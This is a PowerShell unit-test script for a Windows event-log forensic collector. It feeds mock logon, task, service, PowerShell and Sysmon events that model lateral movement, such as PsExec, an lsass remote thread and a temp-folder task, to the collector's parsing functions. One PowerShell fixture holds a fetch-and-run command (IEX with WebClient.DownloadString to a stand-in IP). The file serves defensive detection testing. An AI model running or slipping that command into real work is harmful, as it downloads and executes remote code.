# Unit checks for the collector's own functions, run against mock events.
#
# The collector's helpers live inside its collection scriptblock (they have to: the
# scriptblock is what runs on a remote host over WinRM). This script pulls those function
# definitions out of the collector's syntax tree, defines them here, and feeds them events
# shaped like the EventLogRecord objects Get-WinEvent returns. It runs under Windows
# PowerShell 5.1 (the collector's target) and PowerShell 7. Called by tests/test_afa.py.
#
# Output: one line per check ("ok <name>" or "FAIL <name>: <why>"); exit code 1 on failure.
param([string]$Collector = (Join-Path $PSScriptRoot '..\collector\Invoke-AfaCollect.ps1'))

$ErrorActionPreference = 'Stop'
$tokens = $null; $errors = $null
$ast = [System.Management.Automation.Language.Parser]::ParseFile((Resolve-Path $Collector), [ref]$tokens, [ref]$errors)
if ($errors.Count) { Write-Output "FAIL parse: $($errors[0].Message)"; exit 1 }

# the collection scriptblock: `$CollectCore = { ... }`
$core = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.AssignmentStatementAst] -and
                    "$($n.Left)" -eq '$CollectCore' }, $true)
$body = $core.Right.Expression.ScriptBlock
foreach ($fn in $body.FindAll({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] }, $true)) {
  . ([scriptblock]::Create($fn.Extent.Text))
}
# the labels and log names the functions read from the scriptblock's scope
foreach ($st in $body.EndBlock.Statements) {
  if ($st -is [System.Management.Automation.Language.AssignmentStatementAst] -and
      "$($st.Left)" -in @('$EventLabels', '$RdpLog', '$TaskLog')) { . ([scriptblock]::Create($st.Extent.Text)) }
}
# the targets table and builtin SIDs from the top of the script
foreach ($st in $ast.EndBlock.Statements) {
  if ($st -is [System.Management.Automation.Language.AssignmentStatementAst] -and
      "$($st.Left)" -in @('$BuiltinSids', '$NotBuiltin', '$SysmonChannel', '$EventTargets', '$CollectorVersion')) { . ([scriptblock]::Create($st.Extent.Text)) }
}

$script:failed = 0
function Check([string]$name, [scriptblock]$test) {
  try {
    $r = & $test
    if ($r -eq $true) { Write-Output "ok $name" } else { $script:failed++; Write-Output "FAIL ${name}: got $r" }
  } catch { $script:failed++; Write-Output "FAIL ${name}: $($_.Exception.Message)" }
}

# A mock of System.Diagnostics.Eventing.Reader.EventLogRecord: Id, TimeCreated, RecordId,
# ProcessId, UserId, Properties (positional values) and ToXml() (named EventData).
function New-MockEvent([int]$Id, [System.Collections.Specialized.OrderedDictionary]$Data,
                       [string]$Time = '2026-05-02T09:30:00Z', [int]$ProcessId = 4321, [string]$UserData = '') {
  $props = @($Data.Values | ForEach-Object { [pscustomobject]@{ Value = $_ } })
  $xmlData = ($Data.GetEnumerator() | ForEach-Object {
    "<Data Name=`"$($_.Key)`">$([System.Security.SecurityElement]::Escape([string]$_.Value))</Data>" }) -join ''
  $body = if ($UserData) { "<UserData>$UserData</UserData>" } else { "<EventData>$xmlData</EventData>" }
  $xml = "<Event xmlns=`"http://schemas.microsoft.com/win/2004/08/events/event`"><System><EventID>$Id</EventID></System>$body</Event>"
  $o = [pscustomobject]@{ Id = $Id; TimeCreated = ([datetime]::Parse($Time).ToUniversalTime()); RecordId = 100
                          ProcessId = $ProcessId; UserId = $null; Properties = $props; _xml = $xml }
  $o | Add-Member -MemberType ScriptMethod -Name ToXml -Value { $this._xml }
  $o | Add-Member -MemberType ScriptMethod -Name Dispose -Value { }
  return $o
}

$logon = [ordered]@{
  SubjectUserSid = 'S-1-0-0'; SubjectUserName = '-'; SubjectDomainName = '-'; SubjectLogonId = '0x0'
  TargetUserSid = 'S-1-5-21-1-2-3-1001'; TargetUserName = 'svc_backup'; TargetDomainName = 'DB-02'; TargetLogonId = '0x3e7a12'
  LogonType = '3'; LogonProcessName = 'NtLmSsp '; AuthenticationPackageName = 'NTLM'; WorkstationName = 'WEB-01'
  LogonGuid = '{00000000-0000-0000-0000-000000000000}'; TransmittedServices = '-'; LmPackageName = 'NTLM V2'; KeyLength = '128'
  ProcessId = '0x0'; ProcessName = '-'; IpAddress = '192.0.2.11'; IpPort = '49822'
}

Check 'targets: each one event ID, newest-first cap, 4624 and 4672 filtered at the source' {
  $ids = @($EventTargets | ForEach-Object { "$($_.Log)|$($_.Id)" })
  ($ids.Count -eq ($ids | Select-Object -Unique).Count) -and
  ($EventTargets | Where-Object { $_.Id -eq 4624 }).Filter -like "*TargetUserSid']!='S-1-5-18'*" -and
  @($EventTargets | Where-Object { $_.Log -like '*RDPClient*' }).Count -eq 5 -and
  @($EventTargets | Where-Object { $_.Id -in 4698, 4699 -and $_.Log -eq 'Security' }).Count -eq 2 -and
  $CollectorVersion -eq '2.4.0'
}

Check 'sysmon targets: present, tagged Sysmon, all on the Sysmon channel (gated, never Security/System)' {
  @($EventTargets | Where-Object { $_.Sysmon }).Count -ge 15 -and
  @($EventTargets | Where-Object { $_.Sysmon -and $_.Log -ne $SysmonChannel }).Count -eq 0 -and
  @($EventTargets | Where-Object { $_.Sysmon -and $_.Id -in 7,8,10,25 }).Count -eq 4 -and
  @($EventTargets | Where-Object { -not $_.Sysmon -and $_.Log -eq $SysmonChannel }).Count -eq 0
}

Check '4624: account, domain, auth package, logon process, logon id, source' {
  $e = ConvertTo-AfaEvent (New-MockEvent 4624 $logon) 'Security'
  ($e.user -eq 'svc_backup') -and ($e.target_domain -eq 'DB-02') -and ($e.auth_package -eq 'NTLM') -and
  ($e.logon_process -eq 'NtLmSsp') -and ($e.logon_id -eq '0x3e7a12') -and ($e.logon_type -eq '3') -and
  ($e.src_ip -eq '192.0.2.11') -and ($e.src_host -eq 'WEB-01') -and ($e.ts -like '2026-05-02T09:30:00*') -and
  ($e.detail -eq 'An account was successfully logged on (account: DB-02\svc_backup, type 3, NTLM) from WEB-01') -and
  ($e.process -eq '')
}

Check '4624: every key present, loopback source dropped' {
  $l = [ordered]@{}; foreach ($k in $logon.Keys) { $l[$k] = $logon[$k] }
  $l.IpAddress = '127.0.0.1'; $l.WorkstationName = '-'
  $e = ConvertTo-AfaEvent (New-MockEvent 4624 $l) 'Security'
  $keys = 'ts event_id channel computer user process parent_process cmdline dst_ip detail logon_type src_ip src_host subject_user target_host target_info net_address service_name target_domain auth_package logon_process logon_id subject_logon_id task_name client_process_id rpc_locality account_hash' -split ' '
  (@($keys | Where-Object { -not $e.Contains($_) }).Count -eq 0) -and ($e.src_ip -eq '') -and ($e.src_host -eq '')
}

Check '4648: the source side, with the domain of the credentials used' {
  $d = [ordered]@{ SubjectUserSid = 'S-1-5-21-9'; SubjectUserName = 'jdoe'; SubjectDomainName = 'WEB-01'; SubjectLogonId = '0x1a2b'
    LogonGuid = '{0}'; TargetUserName = 'svc_backup'; TargetDomainName = 'DB-02'; TargetLogonGuid = '{0}'
    TargetServerName = 'DB-02'; TargetInfo = 'cifs/DB-02'; ProcessId = '0x10'; ProcessName = 'C:\Users\Public\PsExec.exe'
    IpAddress = '192.0.2.12'; IpPort = '445' }
  $e = ConvertTo-AfaEvent (New-MockEvent 4648 $d) 'Security'
  ($e.user -eq 'svc_backup') -and ($e.target_domain -eq 'DB-02') -and ($e.subject_user -eq 'jdoe') -and
  ($e.subject_logon_id -eq '0x1a2b') -and ($e.target_host -eq 'DB-02') -and ($e.target_info -eq 'cifs/DB-02') -and
  ($e.process -eq 'PsExec.exe') -and ($e.net_address -eq '192.0.2.12')
}

Check '4688: the account the process runs as, and its logon session' {
  $d = [ordered]@{ SubjectUserSid = 'S-1-5-18'; SubjectUserName = 'DB-02$'; SubjectDomainName = 'CORP'; SubjectLogonId = '0x3e7'
    NewProcessId = '0x1f4'; NewProcessName = 'C:\Windows\System32\mmc.exe'; TokenElevationType = '%%1936'; ProcessId = '0x2c0'
    CommandLine = 'C:\Windows\system32\mmc.exe -Embedding'; TargetUserSid = 'S-1-5-21-1'; TargetUserName = 'svc_backup'
    TargetDomainName = 'CORP'; TargetLogonId = '0x9f00aa'; ParentProcessName = 'C:\Windows\System32\svchost.exe'; MandatoryLabel = 'S-1-16-12288' }
  $e = ConvertTo-AfaEvent (New-MockEvent 4688 $d) 'Security'
  ($e.process -eq 'mmc.exe') -and ($e.parent_process -eq 'svchost.exe') -and ($e.user -eq 'svc_backup') -and
  ($e.logon_id -eq '0x9f00aa') -and ($e.subject_logon_id -eq '0x3e7') -and ($e.cmdline -like '*-Embedding')
}

Check '4698: task name, what it runs, who created it, how the RPC call arrived' {
  $task = '<?xml version="1.0" encoding="UTF-16"?><Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><RegistrationInfo><Author>CORP\svc_backup</Author></RegistrationInfo><Principals><Principal id="Author"><UserId>S-1-5-18</UserId></Principal></Principals><Actions Context="Author"><Exec><Command>C:\Windows\Temp\u.exe</Command><Arguments>-q</Arguments></Exec></Actions></Task>'
  $d = [ordered]@{ SubjectUserSid = 'S-1-5-21-1'; SubjectUserName = 'svc_backup'; SubjectDomainName = 'CORP'; SubjectLogonId = '0x9f00aa'
    TaskName = '\Updater'; TaskContent = $task; ClientProcessStartKey = '0'; ClientProcessId = '0'; ParentProcessId = '0'
    RpcCallClientLocality = '0'; FQDN = 'DB-02.corp.example' }
  $e = ConvertTo-AfaEvent (New-MockEvent 4698 $d) 'Security'
  ($e.task_name -eq '\Updater') -and ($e.cmdline -eq 'C:\Windows\Temp\u.exe -q') -and ($e.process -eq 'u.exe') -and
  ($e.subject_user -eq 'svc_backup') -and ($e.subject_logon_id -eq '0x9f00aa') -and ($e.client_process_id -eq '0') -and
  ($e.rpc_locality -eq '0') -and ($e.target_info -eq 'CORP\svc_backup') -and
  ($e.detail -eq 'A scheduled task was created: \Updater -> C:\Windows\Temp\u.exe -q (by svc_backup)')
}

Check '4697: the installer and its logon session' {
  $d = [ordered]@{ SubjectUserSid = 'S-1-5-21-1'; SubjectUserName = 'svc_backup'; SubjectDomainName = 'DB-02'; SubjectLogonId = '0x3e7a12'
    ServiceName = 'PSEXESVC'; ServiceFileName = '%SystemRoot%\PSEXESVC.exe'; ServiceType = '0x10'; ServiceStartType = '3'; ServiceAccount = 'LocalSystem' }
  $e = ConvertTo-AfaEvent (New-MockEvent 4697 $d) 'Security'
  ($e.service_name -eq 'PSEXESVC') -and ($e.subject_logon_id -eq '0x3e7a12') -and ($e.process -eq 'PSEXESVC.exe') -and ($e.user -eq 'LocalSystem')
}

Check '1102: who cleared the log (UserData, not EventData)' {
  $ud = '<LogFileCleared xmlns="http://manifests.microsoft.com/win/2004/08/windows/eventlog"><SubjectUserSid>S-1-5-21-1</SubjectUserSid><SubjectUserName>jdoe</SubjectUserName><SubjectDomainName>WEB-01</SubjectDomainName><SubjectLogonId>0x1a2b</SubjectLogonId></LogFileCleared>'
  $e = ConvertTo-AfaEvent (New-MockEvent 1102 ([ordered]@{}) -UserData $ud) 'Security'
  ($e.subject_user -eq 'jdoe') -and ($e.subject_logon_id -eq '0x1a2b') -and ($e.detail -eq 'The audit log was cleared')
}

Check '4104: the script text is kept, the detail is one line' {
  $d = [ordered]@{ MessageNumber = '1'; MessageTotal = '1'; ScriptBlockText = "IEX (New-Object Net.WebClient)`r`n  .DownloadString('http://198.51.100.5/a')"; ScriptBlockId = '{1}'; Path = '' }
  $e = ConvertTo-AfaEvent (New-MockEvent 4104 $d) 'Microsoft-Windows-PowerShell/Operational'
  ($e.cmdline -like 'IEX*DownloadString*') -and ($e.detail -eq "ScriptBlock: IEX (New-Object Net.WebClient) .DownloadString('http://198.51.100.5/a')") -and ($e.process -eq '')
}

Check 'RDP client: server, address, user-name hash' {
  $rdp = 'Microsoft-Windows-TerminalServices-RDPClient/Operational'
  $a = ConvertTo-AfaEvent (New-MockEvent 1024 ([ordered]@{ Name = 'Server Name'; Value = 'DB-02' })) $rdp
  $b = ConvertTo-AfaEvent (New-MockEvent 1102 ([ordered]@{ Name = 'Server Address'; Value = '192.0.2.12' })) $rdp
  $c = ConvertTo-AfaEvent (New-MockEvent 1029 ([ordered]@{ TraceMessage = 'UmTGMgTFbA35+PSgMOoZ2ToPpAK+awC010ZOYWQQIfc=-' })) $rdp
  ($a.target_host -eq 'DB-02') -and ($b.net_address -eq '192.0.2.12') -and
  ($c.account_hash -eq 'UmTGMgTFbA35+PSgMOoZ2ToPpAK+awC010ZOYWQQIfc=-') -and ($a.channel -eq $rdp) -and ($a.event_id -eq 1024)
}

Check 'combination keys: positions for busy IDs, names for the rest' {
  $t = $EventTargets | Where-Object { $_.Id -eq 4624 } | Select-Object -First 1
  $k = Get-ComboKey $t (New-MockEvent 4624 $logon)
  $t2 = $EventTargets | Where-Object { $_.Id -eq 4698 } | Select-Object -First 1
  $k2 = Get-ComboKey $t2 (New-MockEvent 4698 ([ordered]@{ SubjectUserSid = 'x'; SubjectUserName = 'a'; SubjectDomainName = 'b'; SubjectLogonId = '0x1'; TaskName = '\Updater'; TaskContent = '' }))
  ($k -eq 'svc_backup|db-02|3|192.0.2.11|web-01|ntlm') -and ($k2 -eq '\updater')
}

Check 'skip: built-in SIDs, computer accounts, the collector''s own script blocks' {
  $t = $EventTargets | Where-Object { $_.Id -eq 4624 } | Select-Object -First 1
  $sys = [ordered]@{}; foreach ($k in $logon.Keys) { $sys[$k] = $logon[$k] }; $sys.TargetUserSid = 'S-1-5-18'
  $mac = [ordered]@{}; foreach ($k in $logon.Keys) { $mac[$k] = $logon[$k] }; $mac.TargetUserName = 'DB-02$'
  $ps = $EventTargets | Where-Object { $_.Id -eq 4104 } | Select-Object -First 1
  ((Get-SkipReason $t (New-MockEvent 4624 $sys)) -eq 'builtin') -and
  ((Get-SkipReason $t (New-MockEvent 4624 $mac)) -eq 'computer') -and
  ((Get-SkipReason $t (New-MockEvent 4624 $logon)) -eq '') -and
  ((Get-SkipReason $ps (New-MockEvent 4104 ([ordered]@{ ScriptBlockText = 'x' }) -ProcessId $PID)) -eq 'self') -and
  ((Get-SkipReason $ps (New-MockEvent 4104 ([ordered]@{ ScriptBlockText = 'x' }) -ProcessId 1)) -eq '')
}

Check 'image name of a service or task command' {
  ((Get-ImageName '"C:\Program Files\App X\svc.exe" -run') -eq 'svc.exe') -and ((Get-ImageName '%COMSPEC% /Q /c whoami') -eq 'cmd.exe') -and
  ((Get-ImageName '%SystemRoot%\PSEXESVC.exe') -eq 'PSEXESVC.exe')
}

Check 'JSON files are always arrays (empty, one item, many)' {
  $e0 = ConvertTo-Json -InputObject @(@() | Where-Object { $null -ne $_ }) -Depth 6
  $e1 = ConvertTo-Json -InputObject @(@([ordered]@{ a = 1 }) | Where-Object { $null -ne $_ }) -Depth 6
  ($e0 -replace '\s', '') -eq '[]' -and ($e1 -replace '\s', '') -eq '[{"a":1}]'
}

Check 'sysmon 8: CreateRemoteThread read from its own EventData (source, target, start)' {
  $e8 = [ordered]@{ UtcTime = '2026-05-02 09:31:00.123'; SourceProcessGuid = '{aa}'; SourceProcessId = '4444'
    SourceImage = 'C:\Users\Public\a.exe'; TargetProcessGuid = '{bb}'; TargetProcessId = '600'
    TargetImage = 'C:\Windows\System32\lsass.exe'; NewThreadId = '7'; StartAddress = '0x1A2B3C'; StartModule = ''; StartFunction = '' }
  $r = ConvertTo-AfaSysmonEvent (New-MockEvent 8 $e8)
  ($r.channel -eq 'sysmon') -and ($r.event_id -eq 8) -and ($r.source_image -eq 'C:\Users\Public\a.exe') -and
  ($r.target_image -eq 'C:\Windows\System32\lsass.exe') -and ($r.start_address -eq '0x1A2B3C') -and
  ($r.detail -like 'CreateRemoteThread*lsass.exe*')
}

Check 'sysmon 7: ImageLoad carries the module path, signature and SHA-256' {
  $e7 = [ordered]@{ UtcTime = '2026-05-02 09:32:00.000'; ProcessId = '5555'; Image = 'C:\Program Files\App\app.exe'
    ImageLoaded = 'C:\Users\Public\version.dll'; Signed = 'false'; SignatureStatus = 'Unavailable'
    Hashes = 'SHA256=ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789,IMPHASH=00' }
  $r = ConvertTo-AfaSysmonEvent (New-MockEvent 7 $e7)
  ($r.image_loaded -eq 'C:\Users\Public\version.dll') -and ($r.signed -eq 'false') -and
  ($r.sha256 -eq 'ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789') -and
  ($r.detail -like 'Image loaded: *version.dll*into*app.exe*')
}

Check 'sysmon self-skip: the collector''s own process id is set aside' {
  $t7 = $EventTargets | Where-Object { $_.Sysmon -and $_.Id -eq 7 } | Select-Object -First 1
  $mine = [ordered]@{ ProcessId = "$PID"; Image = 'x'; ImageLoaded = 'y' }
  $other = [ordered]@{ ProcessId = '1'; Image = 'x'; ImageLoaded = 'y' }
  ((Get-SkipReason $t7 (New-MockEvent 7 $mine)) -eq 'self') -and
  ((Get-SkipReason $t7 (New-MockEvent 7 $other)) -eq '')
}

if ($script:failed) { exit 1 } else { exit 0 }
